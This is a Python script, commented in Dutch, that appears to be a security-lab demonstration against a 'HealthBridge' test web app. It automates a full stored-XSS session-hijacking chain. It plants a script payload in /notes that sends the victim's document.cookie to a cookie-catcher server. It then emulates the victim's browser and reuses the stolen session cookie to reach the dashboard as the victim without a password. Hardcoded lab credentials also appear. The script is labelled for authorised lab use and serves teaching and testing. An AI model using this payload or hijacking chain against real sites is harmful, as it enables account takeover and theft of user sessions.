#!/usr/bin/env python3
"""
mitm_demo.py — XSS session capture ("MitM"-achtige) demo tegen HealthBridge-lab
===============================================================================
Demonstreert de volledige keten geautomatiseerd en end-to-end:

  1. AANVALLER plant een stored-XSS payload via /notes (het injectiepunt).
  2. SLACHTOFFER logt in en opent /notes.
  3. De payload stuurt de session-cookie van het slachtoffer naar de
     cookie-catcher (een in-process listener die hier de aanvallersserver speelt).
  4. AANVALLER hergebruikt de buitgemaakte cookie en is ingelogd als het
     slachtoffer — zonder wachtwoord.

Stap 3 wordt uitgevoerd door het gedrag van de browser van het slachtoffer te
emuleren: de geïnjecteerde <script> leest document.cookie en doet een request
naar de catcher. Zo werkt de demo deterministisch zonder headless browser.
(Voor een echte live-demo met een browser: gebruik live_capture.py — dat start
zelf een cookie-catcher en wacht tot een slachtoffer inlogt.)

Alleen voor de eigen, geautoriseerde HealthBridge-labomgeving.

Gebruik (standaard-URL = de Azure-lab-app):
  python mitm_demo.py
  python mitm_demo.py --victim admin --victim-pass admin123
  python mitm_demo.py --url http://localhost:8080        # lokaal testen
"""
import argparse
import re
import threading
import time
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs, quote

import requests


# --------------------------------------------------------------------------- #
#  In-process cookie catcher (de aanvallersserver)
# --------------------------------------------------------------------------- #
CAPTURED: list[str] = []


class _Catch(BaseHTTPRequestHandler):
    def do_GET(self):
        q = parse_qs(urlparse(self.path).query)
        cookie = (q.get("c") or [""])[0]
        if cookie:
            CAPTURED.append(cookie)
            print(f"    \033[91m[CATCHER] cookie ontvangen:\033[0m {cookie}")
        self.send_response(200); self.send_header("Content-Type", "image/gif"); self.end_headers()
        self.wfile.write(b"GIF89a")

    def log_message(self, *a):
        pass


def start_catcher(port: int) -> ThreadingHTTPServer:
    srv = ThreadingHTTPServer(("127.0.0.1", port), _Catch)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


# --------------------------------------------------------------------------- #
#  Demo
# --------------------------------------------------------------------------- #
def login(base: str, user: str, pwd: str) -> requests.Session:
    s = requests.Session()
    s.post(f"{base}/login", data={"username": user, "password": pwd}, timeout=20)
    return s


def main():
    ap = argparse.ArgumentParser(description="XSS session capture demo")
    ap.add_argument("--url", default="https://healthbridge-lab-app.azurewebsites.net")
    ap.add_argument("--attacker", default="admin", help="login voor de aanvaller (geldige creds)")
    ap.add_argument("--attacker-pass", default="admin123")
    ap.add_argument("--victim", default="dr.peeters")
    ap.add_argument("--victim-pass", default="Peeters!456")
    ap.add_argument("--catcher-port", type=int, default=9000)
    a = ap.parse_args()
    base = a.url.rstrip("/")
    catcher = f"http://127.0.0.1:{a.catcher_port}/steal"

    print(f"\n=== XSS session capture demo tegen {base} ===\n")
    start_catcher(a.catcher_port)
    print(f"[*] Aanvallersserver (catcher) actief op {catcher}\n")

    # 1) Aanvaller plant de XSS-payload via /notes
    print("[1] AANVALLER plant stored-XSS payload via /notes")
    atk = login(base, a.attacker, a.attacker_pass)
    marker = f"PM-{int(time.time())}"
    payload = (f'<span>{marker}</span>'
               f'<script>new Image().src="{catcher}?c="+encodeURIComponent(document.cookie);</script>')
    atk.post(f"{base}/notes", data={"content": payload}, timeout=20)
    print(f"    payload geplaatst (marker {marker}):")
    print(f"    {payload}\n")

    # 2) Slachtoffer logt in en opent /notes
    print(f"[2] SLACHTOFFER '{a.victim}' logt in en opent /notes")
    vic = login(base, a.victim, a.victim_pass)
    vic_cookie = vic.cookies.get("session")
    html = vic.get(f"{base}/notes", timeout=20).text
    print(f"    sessie van slachtoffer: session={vic_cookie}\n")

    # 3) Emuleer de browser van het slachtoffer: voer de geïnjecteerde <script> uit
    print("[3] Browser van slachtoffer voert de payload uit (document.cookie -> catcher)")
    m = re.search(r'new Image\(\)\.src="([^"]+?\?c=)"', html)
    if not m:
        print("    [-] payload niet teruggevonden in /notes — stop."); return
    exfil_base = m.group(1)
    # document.cookie levert "session=<waarde>" (HttpOnly staat uit)
    doc_cookie = f"session={vic_cookie}"
    requests.get(exfil_base + quote(doc_cookie), timeout=20)
    time.sleep(0.3)

    if not CAPTURED:
        print("    [-] geen cookie opgevangen — stop."); return
    stolen = CAPTURED[-1]
    stolen_val = stolen.split("session=", 1)[1] if "session=" in stolen else stolen
    print(f"    [+] buitgemaakt: {stolen}\n")

    # 4) Aanvaller hergebruikt de buitgemaakte cookie
    print("[4] AANVALLER hergebruikt de buitgemaakte cookie op /dashboard")
    hij = requests.Session()
    hij.cookies.set("session", stolen_val)
    r = hij.get(f"{base}/dashboard", allow_redirects=False, timeout=20)
    ok = r.status_code == 200 and "Welkom terug," in r.text
    who = r.text.split("Welkom terug,", 1)[1].split("<", 1)[0].strip() if ok else "-"
    print(f"    /dashboard: HTTP {r.status_code} — ingelogd als: {who}")
    if ok:
        print(f"\n    \033[92m[+] Sessie overgenomen: aanvaller is nu '{who}' "
              f"zonder wachtwoord.\033[0m")
    print()


if __name__ == "__main__":
    main()
